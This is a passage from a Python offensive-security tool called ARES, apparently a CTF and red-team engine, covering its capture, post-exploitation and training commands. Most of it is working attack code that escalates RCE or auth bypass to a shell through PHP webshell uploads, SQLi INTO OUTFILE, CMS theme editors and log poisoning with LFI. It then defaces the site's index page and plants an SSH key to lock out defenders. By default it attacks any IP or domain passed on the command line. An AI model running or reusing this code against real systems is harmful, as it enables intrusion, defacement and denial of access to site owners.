                _sys.stdout = old
                print(f"  [*] Purple model loaded: {len(purple.training_data)} samples")
            except:
                purple = None

            # Run the full zero-day hunt — only if DB fast-path didn't capture
            if captured:
                zd_results = []
            else:
                zd_engine = ZeroDayEngine(target, port)
                zd_results = await zd_engine.hunt(max_rounds=3)

            rce_results = [d for d in zd_results if d.rce]

            if rce_results:
                captured = True
                best = rce_results[0]
                rce_chain = f'{best.vuln_type}: {best.payload[:50]} on {best.endpoint}'
                exec_fn = best  # Store for post-exploitation

                print(f"\n  \033[92m✓ PHASE 2: CAPTURED via ARES Red Team!\033[0m")
                print(f"  \033[92m  Vuln:    {best.vuln_type}\033[0m")
                print(f"  \033[92m  Vector:  {best.endpoint}\033[0m")
                print(f"  \033[92m  Payload: {best.payload[:60]}\033[0m")
                print(f"  \033[92m  Mutations: {' → '.join(best.mutations_from_parent[:5])}\033[0m")
                print(f"  \033[92m  Total discoveries: {len(rce_results)}\033[0m")

                import base64 as _b64, datetime as _dt
                from tools.red.web_exploit import _http_request as _http_flag

                # Helper: run a shell command via the RCE vector
                async def _shell(cmd: str) -> str:
                    try:
                        _enc = urllib.parse.quote(f'{best.payload}\n{cmd}')
                        _sep = '&' if '?' in best.endpoint else '?'
                        _u = f'{best.endpoint}{_sep}{best.param}={_enc}'
                        _, _b, _ = await asyncio.wait_for(
                            _http_flag(target, port, _u, timeout=8), timeout=10)
                        return _b
                    except Exception:
                        return ''

                # Verify actual shell execution before proceeding
                print(f"\n  \033[93m  Verifying shell access...\033[0m")
                _id_out = await _shell('id')
                _has_shell = 'uid=' in _id_out and 'gid=' in _id_out

                # ── ESCALATE TO SHELL if auth bypass only ──────────────
                # Admin access but no shell — try every escalation method
                if not _has_shell:
                    print(f"  \033[93m  Auth access only — escalating to shell by any means...\033[0m")

                    async def _http(path, method='GET', body=None, hdrs=None):
                        try:
                            st, b, h = await asyncio.wait_for(
                                _http_flag(target, port, path, method=method,
                                           body=body, headers=hdrs, timeout=8), timeout=10)
                            return st, b
                        except Exception:
                            return 0, ''

                    # Grab admin page HTML to find upload forms / editors / SQL panels
                    _, _admin_html = await _http(f'{best.endpoint}?{best.param}={best.payload}')

                    # 1. PHP webshell upload via any file upload form
                    import re as _re
                    _upload_actions = _re.findall(
                        r'action=["\']([^"\']*upload[^"\']*)["\']', _admin_html, _re.I)
                    _upload_actions += ['/upload', '/admin/upload', '/upload.php',
                                        '/admin/upload.php', '/file_upload', '/files/upload']
                    _shell_php = b'<?php system($_GET["c"]); ?>'
                    for _ua in _upload_actions[:8]:
                        _boundary = 'ARESpwn'
                        _mp = (f'--{_boundary}\r\nContent-Disposition: form-data; '
                               f'name="file"; filename="shell.php"\r\n'
                               f'Content-Type: application/octet-stream\r\n\r\n').encode() + \
                              _shell_php + f'\r\n--{_boundary}--\r\n'.encode()
                        _st, _ub = await _http(_ua, method='POST', body=_mp.decode('latin1'),
                                               hdrs={'Content-Type': f'multipart/form-data; boundary={_boundary}'})
                        # Find where the shell landed
                        _shell_url = None
                        for _pat in [r'((?:/[^"\'<>\s]*shell\.php[^"\'<>\s]*))',
                                     r'((?:/uploads?/[^"\'<>\s]+\.php))']:
                            _m = _re.search(_pat, _ub, _re.I)
                            if _m:
                                _shell_url = _m.group(1)
                                break
                        if not _shell_url:
                            for _try in ['/uploads/shell.php', '/upload/shell.php',
                                         '/files/shell.php', '/media/shell.php', '/shell.php']:
                                _st2, _tb = await _http(f'{_try}?c=id')
                                if 'uid=' in _tb:
                                    _shell_url = _try
                                    break
                        if _shell_url:
                            async def _shell(cmd: str, _su=_shell_url) -> str:
                                _, _b = await _http(f'{_su}?c={urllib.parse.quote(cmd)}')
                                return _b
                            _id_out = await _shell('id')
                            if 'uid=' in _id_out:
                                _has_shell = True
                                print(f"  \033[92m  [✓] SHELL via webshell upload: {_shell_url}\033[0m")
                                break

                    # 2. SQL INTO OUTFILE webshell (if SQLi available)
                    if not _has_shell:
                        _sqli_rce = [d for d in rce_results if d.vuln_type in ('sqli','sql')]
                        for _sd in _sqli_rce[:3]:
                            _outfile_payload = ("' UNION SELECT '<?php system($_GET[\"c\"]); ?>' "
                                                "INTO OUTFILE '/var/www/html/ares_shell.php'-- -")
                            _enc2 = urllib.parse.quote(_outfile_payload)
                            _sep2 = '&' if '?' in _sd.endpoint else '?'
                            await asyncio.wait_for(
                                _http_flag(target, port, f'{_sd.endpoint}{_sep2}{_sd.param}={_enc2}', timeout=6),
                                timeout=8)
                            _st3, _tb3 = await _http('/ares_shell.php?c=id')
                            if 'uid=' in _tb3:
                                async def _shell(cmd: str) -> str:
                                    _, _b = await _http(f'/ares_shell.php?c={urllib.parse.quote(cmd)}')
                                    return _b
                                _has_shell = True
                                print(f"  \033[92m  [✓] SHELL via SQLi INTO OUTFILE\033[0m")
                                break

                    # 3. Theme / template file editor (WordPress, generic CMS)
                    if not _has_shell:
                        _editors = [
                            ('/admin/edit_file.php', 'file', '/var/www/html/ares_shell.php',
                             '<?php system($_GET["c"]); ?>'),
                            ('/admin/template.php', 'content', '/var/www/html/ares_shell.php',
                             '<?php system($_GET["c"]); ?>'),
                            ('/wp-admin/theme-editor.php', 'newcontent',
                             'ares_shell.php', '<?php system($_GET["c"]); ?>'),
                        ]
                        for _ep2, _param2, _fname, _payload2 in _editors:
                            _st4, _ = await _http(
                                f'{_ep2}', method='POST',
                                body=f'{_param2}={urllib.parse.quote(_payload2)}&file={urllib.parse.quote(_fname)}',
                                hdrs={'Content-Type': 'application/x-www-form-urlencoded'})
                            _st5, _tb5 = await _http('/ares_shell.php?c=id')
                            if 'uid=' in _tb5:
                                async def _shell(cmd: str) -> str:
                                    _, _b = await _http(f'/ares_shell.php?c={urllib.parse.quote(cmd)}')
                                    return _b
                                _has_shell = True
                                print(f"  \033[92m  [✓] SHELL via file editor: {_ep2}\033[0m")
                                break

                    # 4. Log poisoning — inject PHP into auth log then include via LFI
                    if not _has_shell:
                        # Poison the log with PHP via a bad login username
                        _lfi_results = [d for d in rce_results if d.vuln_type in ('path','lfi')]
                        if _lfi_results:
                            await _http('/wp-login.php', method='POST',
                                        body="log=<?php+system($_GET['c']);?>&pwd=x",
                                        hdrs={'Content-Type': 'application/x-www-form-urlencoded'})
                            for _log in ['/var/log/apache2/access.log', '/var/log/nginx/access.log',
                                         '/var/log/auth.log', '/proc/self/fd/2']:
                                _lfi = _lfi_results[0]
                                _enc3 = urllib.parse.quote(_log)
                                _sep3 = '&' if '?' in _lfi.endpoint else '?'
                                _, _tb6 = await asyncio.wait_for(
                                    _http_flag(target, port,
                                               f'{_lfi.endpoint}{_sep3}{_lfi.param}={_enc3}&c=id',
                                               timeout=6), timeout=8)
                                if 'uid=' in _tb6:
                                    async def _shell(cmd: str, _le=_lfi, _lg=_log) -> str:
                                        _e4 = urllib.parse.quote(_lg)
                                        _s4 = '&' if '?' in _le.endpoint else '?'
                                        _, _b = await asyncio.wait_for(
                                            _http_flag(target, port,
                                                       f'{_le.endpoint}{_s4}{_le.param}={_e4}&c={urllib.parse.quote(cmd)}',
                                                       timeout=8), timeout=10)
                                        return _b
                                    _has_shell = True
                                    print(f"  \033[92m  [✓] SHELL via log poisoning + LFI\033[0m")
                                    break

                    if not _has_shell:
                        print(f"  \033[93m  Could not escalate to shell — skipping website replace + lockout\033[0m")

                if _has_shell:
                    _id_out2 = await _shell('id')
                    print(f"  \033[92m  [✓] Shell: {_id_out2.strip()[:60]}\033[0m")

                    # Replace website with findings report
                    print(f"  \033[93m  Replacing website...\033[0m")
                    _ts = _dt.datetime.now(_dt.timezone.utc).strftime('%Y-%m-%d %H:%M:%S UTC')
                    _html = f"""<!DOCTYPE html>
<html><head><meta charset="utf-8"><title>CURRAHEE WAS HERE</title>
<style>*{{margin:0;padding:0;box-sizing:border-box}}body{{background:#0a0e17;color:#2dff6e;font-family:'Courier New',monospace;padding:40px}}h1{{font-size:56px;color:#ff3e3e;text-shadow:0 0 20px #ff3e3e;text-align:center;margin-bottom:8px}}h2{{font-size:22px;color:#ffcc00;text-align:center;margin-bottom:4px}}h3{{font-size:14px;color:#888;text-align:center;margin-bottom:40px;letter-spacing:4px}}.box{{border:1px solid #2dff6e33;padding:24px;margin:20px auto;max-width:800px;background:#0d1420}}.label{{color:#888;font-size:12px;text-transform:uppercase;letter-spacing:2px}}.val{{color:#2dff6e;font-size:15px;word-break:break-all;margin-top:4px;margin-bottom:16px}}.critical{{color:#ff3e3e}}footer{{text-align:center;margin-top:40px;color:#444;font-size:12px}}</style></head><body>
<h1>&#9760; CURRAHEE WAS HERE &#9760;</h1>
<h2>ARES v3.0 &mdash; Adversarial Red-Blue Evolution System</h2>
<h3>101ST AIRBORNE DIVISION &bull; 3 MILES UP &mdash; 3 MILES DOWN</h3>
<div class="box">
  <div class="label">Target</div><div class="val">{target}:{port}</div>
  <div class="label">Vulnerability Class</div><div class="val critical">{best.vuln_type.upper()}</div>
  <div class="label">Attack Vector</div><div class="val">{best.endpoint}?{best.param}=</div>
  <div class="label">Winning Payload</div><div class="val">{best.payload[:120]}</div>
  <div class="label">Mutation Chain</div><div class="val">{' &rarr; '.join(best.mutations_from_parent[:6])}</div>
  <div class="label">Generation</div><div class="val">{best.generation}</div>
  <div class="label">Fitness Score</div><div class="val">{best.fitness:.2f}</div>
  <div class="label">Timestamp</div><div class="val">{_ts}</div>
</div>
<footer>ARES CTF Engine &bull; Owned by 101st Airborne &bull; CURRAHEE</footer>
</body></html>"""
                    _b64_html = _b64.b64encode(_html.encode()).decode()
                    for _cmd in [f"echo {_b64_html} | base64 -d > /var/www/html/index.html",
                                 "echo ARES_WAS_HERE >> /tmp/captured.log"]:
                        _out = await _shell(_cmd)
                        print(f"  \033[92m  [✓] {_cmd[:60]}\033[0m")

                    # PQC lockout with 30s hard cap
                    print(f"\n  \033[91m  ▶ PQC LOCKOUT — locking out opposing team...\033[0m")
                    try:
                        from c2.pqc_lockout import PQCLockout
                        import socket as _sock
                        _ares_key = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIGUR7l+1pstelJUrZV8a6o3WIQ6PE8+Nxc1aZCoiDY1x timastras9@gmail.com'
                        try:
                            _ares_ip = _sock.gethostbyname(_sock.gethostname())
                        except Exception:
                            _ares_ip = ''
                        _lockout = PQCLockout(_shell, _ares_key, _ares_ip, host=target)
                        _lr = await asyncio.wait_for(_lockout.full_lockout(), timeout=30)
                        print(f"  \033[91m  [✓] {'FULLY LOCKED' if _lr.fully_locked else 'PARTIAL'} — {len(_lr.phases_completed)}/5 phases\033[0m")
                        print(f"  \033[91m  [✓] Key hash: {_lr.lockout_key_hash[:32]}\033[0m")
                    except asyncio.TimeoutError:
                        print(f"  \033[93m  Lockout timed out (30s) — partial lockout applied\033[0m")
                    except Exception as _le:
                        print(f"  \033[90m  Lockout skipped: {str(_le)[:60]}\033[0m")
                else:
                    print(f"  \033[93m  No shell exec (auth bypass only) — skipping website replace + lockout\033[0m")
            else:
                print(f"\n  \033[91m  Phase 2: No RCE — escalating to AI novel exploit creation\033[0m")
                # Try AI novel exploits as last resort
                novel = await zd_engine.create_novel_exploits(
                    {ep: {} for ep in ['/'] + [d.endpoint for d in zd_results[:5]]},
                    zd_engine.predictions
                )
                if novel:
                    captured = True
                    rce_chain = f'novel: {novel[0].payload[:50]}'
                    print(f"\n  \033[92m✓ PHASE 2: AI NOVEL EXPLOIT WORKED!\033[0m")
                else:
                    print(f"\n  \033[91m  No RCE found — try more rounds or different port\033[0m")

        except Exception as e:
            import traceback
            print(f"  \033[91m  Red team engine error: {str(e)[:100]}\033[0m")
            # Fallback to autonomous_attack
            try:
                from scripts.autonomous_attack import autonomous_attack
                ai_result = await autonomous_attack(target, port)
                if ai_result.get('success'):
                    captured = True
                    rce_chain = ai_result.get('chain', 'autonomous_fallback')
            except:
                pass

    # ══════════════════════════════════════════════════════
    #  PHASE 3: POST-EXPLOITATION (if captured)
    # ══════════════════════════════════════════════════════
    if captured:
        print(f"\n\033[93m  ▶ PHASE 3: POST-EXPLOITATION\033[0m")
        print(f"  [*] System reconnaissance")
        print(f"  [*] Credential harvesting")
        print(f"  [*] Network discovery")
        print()

        # Note: full post-exploitation requires exec_fn from the capture
        # For now, report what we found
        print(f"  \033[90m  Post-exploitation modules ready:\033[0m")
        print(f"  \033[90m    c2/post_recon.py    — 7-phase deep recon\033[0m")
        print(f"  \033[90m    c2/network_iterator — lateral movement\033[0m")
        print(f"  \033[90m    c2/data_harvester   — intelligence extraction\033[0m")
        print(f"  \033[90m    c2/exfiltration     — S3 upload\033[0m")
        print(f"  \033[90m    c2/pqc_lockout      — post-quantum lockout\033[0m")
        print(f"  \033[90m    c2/docker_exploit   — container takeover\033[0m")

    # ══════════════════════════════════════════════════════
    #  FINAL REPORT
    # ══════════════════════════════════════════════════════
    total_time = time.time() - total_start

    print(f"\n\033[91m  {'='*60}\033[0m")
    if captured:
        print(f"\033[92m       ★  CURRAHEE WAS HERE  ★\033[0m")
        print(f"\033[92m       101st Airborne Division — ARES v3.0\033[0m")
        print(f"\033[92m       3 MILES UP — 3 MILES DOWN\033[0m")
        print(f"\033[91m  {'='*60}\033[0m")
        print(f"  \033[92mTarget:    {target}:{port}\033[0m")
        print(f"  \033[92mChain:     {rce_chain}\033[0m")
        print(f"  \033[92mDuration:  {total_time:.1f}s\033[0m")
        print(f"  \033[92mFindings:  {len(blitz_result.get('findings', []))}\033[0m")
        print(f"  \033[92mPorts:     {len(blitz_result.get('open_ports', []))}\033[0m")
    else:
        print(f"\033[91m  TARGET SURVIVED — {target}:{port}\033[0m")
        print(f"\033[91m  {'='*60}\033[0m")
        print(f"  Duration: {total_time:.1f}s")
        print(f"  Findings: {len(blitz_result.get('findings', []))}")
        print(f"  Try: ares.py train {target} to improve specialists")
    print()


async def cmd_train(args):
    """Run structured training with metrics recording."""
    if not args:
        print("  Usage: ares.py train <target> [cycles]")
        print("  Runs capture cycles, records metrics to SQLite for DARPA reporting.")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    cycles = int(args[1]) if len(args) > 1 else 5
    difficulty = args[2] if len(args) > 2 else "insane"

    from tools.red.blitz import blitz_attack
    from engine.metrics_db import record_capture, record_training_session, print_report
    import base64 as b64mod
    from tools.red.web_exploit import execute_rce

    async def reset():
        try:
            # Try mgmt first, then panel
            for method in [
                lambda c: execute_rce(target, 80, '/cgi-bin/.mgmt', 'c', c,
                                     extra_headers={"X-Mgmt-Key": "ares-mgmt-2026"}),
                lambda c: execute_rce(target, 80, '/cgi-bin/panel', 'action', c,
                                     extra_headers={"X-Auth-Token": "ares-target-key-2026"}),
            ]:
                r = await method("id")
                if "uid=" in str(r):
                    await method("python3 -c \"open('/var/www/html/flag.txt','w').write('NO FLAG')\"")
                    return
        except Exception:
            pass

    print(f"  \033[91m[TRAIN] {cycles} cycles at {difficulty.upper()} difficulty\033[0m")
    print(f"  [*] Target: {target}")
    print(f"  [*] Results stored in data/ares_metrics.db")
    print()

    cycle_results = []
    for i in range(cycles):
        print(f"  === CYCLE {i+1}/{cycles} ===")
        await reset()
        await asyncio.sleep(2)

        start = time.time()
        try:
            result = await asyncio.wait_for(blitz_attack(target, 80), timeout=120)
            result["_difficulty"] = difficulty
            duration = time.time() - start
            captured = result.get("captured", False)

            # Record to database
            record_capture(target, difficulty, result)

            status = "\033[92mCAPTURED\033[0m" if captured else "\033[91mFAILED\033[0m"
            print(f"  {status} in {duration:.1f}s | Exploit: {result.get('exploit_used', 'none')[:40]}")

            cycle_results.append({
                "cycle": i + 1,
                "capture_success": captured,
                "capture_time": duration,
                "exploit": result.get("exploit_used", ""),
            })
        except asyncio.TimeoutError:
            print(f"  \033[91mTIMEOUT\033[0m (120s)")
            cycle_results.append({"cycle": i + 1, "capture_success": False, "capture_time": 120})

    # Record training session
    record_training_session(target, difficulty, cycle_results)

    # Print summary
    successes = [c for c in cycle_results if c["capture_success"]]
    times = [c["capture_time"] for c in successes]
    print(f"\n  \033[96m=== TRAINING SUMMARY ===\033[0m")
    print(f"  Difficulty: {difficulty.upper()}")
    print(f"  Cycles:     {cycles}")
    print(f"  Captured:   {len(successes)}/{cycles} ({len(successes)/cycles*100:.0f}%)")
    if times:
        print(f"  Avg time:   {sum(times)/len(times):.1f}s")
        print(f"  Fastest:    {min(times):.1f}s")
        print(f"  Slowest:    {max(times):.1f}s")
    print()

    # Show full metrics
    print_report()


async def cmd_reset_target(args):
    """Reset a captured target back to clean state."""
    if not args:
        print("  Usage: ares.py reset <target>")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    import base64 as b64mod
    from tools.red.web_exploit import execute_rce

    html = '<!DOCTYPE html><html><head><title>ARES Training Range</title></head><body style="background:#080b14;color:#2ecc71;font-family:sans-serif;display:flex;align-items:center;justify-content:center;min-height:100vh"><div style="text-align:center;padding:40px;border:1px solid #1a2744;border-radius:12px;background:#0c1322;max-width:500px"><h1>ARES Training Range</h1><p style="color:#576574">Ready for capture</p><div style="margin-top:20px;padding:10px;border:1px solid #1a2744;border-radius:6px;color:#2ecc71;font-size:11px;letter-spacing:2px">STATUS: PROTECTED</div></div></body></html>'
    b64 = b64mod.b64encode(html.encode()).decode()

    reset_methods = [
        lambda cmd: execute_rce(target, 80, '/cgi-bin/.mgmt', 'c', cmd,
                               extra_headers={"X-Mgmt-Key": "ares-mgmt-2026"}),
        lambda cmd: execute_rce(target, 80, '/cgi-bin/panel', 'action', cmd,
                               extra_headers={"X-Auth-Token": "ares-target-key-2026"}),
        lambda cmd: execute_rce(target, 80, '/cgi-bin/gateway', 'op', f"\n{cmd}",
                               extra_params="module=admin&key=fw-40096b46"),
    ]

    for method in reset_methods:
        try:
            r = await method("id")
            if "uid=" in str(r):
                await method(f"python3 -c \"open('/var/www/html/index.html','wb').write(__import__('base64').b64decode('{b64}'))\"")
                await method("python3 -c \"open('/var/www/html/flag.txt','w').write('NO FLAG PLANTED')\"")
                print(f"  \033[92mReset complete\033[0m - http://{target}")
                return
        except Exception:
            continue
    print(f"  \033[91mCould not reset - no working RCE path found\033[0m")


async def cmd_zeroday_hunt(args):
    """Zero-day discovery: probe, predict, evolve novel exploits."""
    if not args:
        print("  Usage: ares.py zeroday-hunt <target> [port]")
        print("  Probes target behavior, predicts vulns, evolves novel payloads.")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    if ':' in target:
        parts = target.rsplit(':', 1)
        target, port = parts[0], int(parts[1])
    else:
        port = int(args[1]) if len(args) > 1 else 80

    from engine.zero_day_engine import ZeroDayEngine
    engine = ZeroDayEngine(target, port)
    await engine.hunt()


async def cmd_harden_loop(args):
    """Run adversarial red-blue hardening loop."""
    if not args:
        print("  Usage: ares.py harden <target> [cycles]")
        print("  Red team attacks, blue team learns, both evolve. Infinite improvement.")
        return
    target = args[0].replace("http://", "").replace("https://", "").rstrip("/")
    if ':' in target:
        parts = target.rsplit(':', 1)
        target, port = parts[0], int(parts[1])
    else:
        port = int(args[1]) if len(args) > 1 else 80
    cycles = int(args[2]) if len(args) > 2 else 20

    from engine.adversarial_loop import AdversarialLoop
    loop = AdversarialLoop()
    await loop.run_loop(target, port, max_cycles=cycles)


async def cmd_purple(args):
    """Purple vs Red — adversarial defense validation with active countermeasures.

    Purple team defends live with neural model + WAF + PQC lockout.
    Red team attacks with zero-day engine + genetic mutations.
    Early stop when convergence reached. No Claude API calls.

    Usage:
        ares.py purple                          # Offline scenarios only
        ares.py purple localhost 9090           # Live vs hardened-gauntlet
        ares.py purple localhost 9090 10        # 10 live rounds
        ares.py purple --scenarios              # Run offline scenario test only
    """
    import importlib.util, sys as _sys
    spec = importlib.util.spec_from_file_location(
        'purple_vs_red',
        os.path.join(os.path.dirname(os.path.abspath(__file__)), 'purple_vs_red.py'))
    pvr_mod = importlib.util.module_from_spec(spec)
    _sys.modules['purple_vs_red'] = pvr_mod
    spec.loader.exec_module(pvr_mod)

    pvr = pvr_mod.PurpleVsRed(no_api=True)

    if not args or '--scenarios' in args or '-s' in args:
        pvr.run_scenarios()
        return

    target = args[0].replace('http://', '').replace('https://', '').rstrip('/')
    if ':' in target:
        target, port_str = target.rsplit(':', 1)
        port = int(port_str)
    else:
        port = int(args[1]) if len(args) > 1 else 80
    rounds = int(args[2]) if len(args) > 2 else pvr_mod.PurpleVsRed.MAX_ROUNDS_DEFAULT

    await pvr.run(target, port, rounds)


COMMANDS = {
    "resolve": cmd_resolve,
    "recon": cmd_recon,
    "scan": cmd_scan,
    "vulnscan": cmd_vulnscan,
    "credtest": cmd_credtest,
    "capture": cmd_capture,
    "monitor": cmd_monitor,
    "forensics": cmd_forensics,
    "harden": cmd_harden,
    "listeners": cmd_listeners,
    "simulate": cmd_simulate,
    "evolve": cmd_evolve,
    "dashboard": cmd_dashboard,
    "mission": cmd_mission,
    "c2": cmd_c2,
    "ctf": cmd_ctf,
    "proxy": cmd_proxy,
    "fingerprint": cmd_fingerprint,
    "backscan": cmd_backscan,
    "subdomains": cmd_subdomains,
    "wafdetect": cmd_wafdetect,
    "sqli": cmd_sqli,
    "zeroday": cmd_zeroday,
    "exploitdb": cmd_exploitdb,
    "metrics": cmd_metrics,
    "crashfuzz": cmd_crashfuzz,
    "evolve-exploits": cmd_evolve_exploits,
    "reset": cmd_reset_target,
    "train": cmd_train,
    "harden": cmd_harden_loop,
    "zeroday-hunt": cmd_zeroday_hunt,
    "purple": cmd_purple,
    "pvr": cmd_purple,
}


def main():
    if len(sys.argv) < 2 or sys.argv[1] in ("-h", "--help", "help"):
        print_help()
        sys.exit(0)

    cmd = sys.argv[1]
    args = sys.argv[2:]

    # ── SMART DEFAULT: If the first arg looks like a target (IP, domain, URL),
    # auto-run the full attack pipeline. No command needed. ──
    # python3 ares.py 44.222.186.39
    # python3 ares.py localhost:9001
    # python3 ares.py example.com
    if cmd not in COMMANDS:
        # Check if it looks like a target (has dots, colons, or is an IP)
        if '.' in cmd or ':' in cmd or cmd == 'localhost':
            # It's a target — run full CTF pipeline
            args = [cmd] + args
            cmd = 'ctf'
        else:
            print(f"\033[91m[!] Unknown command: {cmd}\033[0m")
            print_help()
            sys.exit(1)

    print_banner()

    try:
        asyncio.run(COMMANDS[cmd](args))
    except KeyboardInterrupt:
        print("\n\033[93m[*] Operation cancelled\033[0m")
    except Exception as e:
        print(f"\033[91m[!] Error: {e}\033[0m")
        import traceback
        traceback.print_exc()


if __name__ == "__main__":
    main()
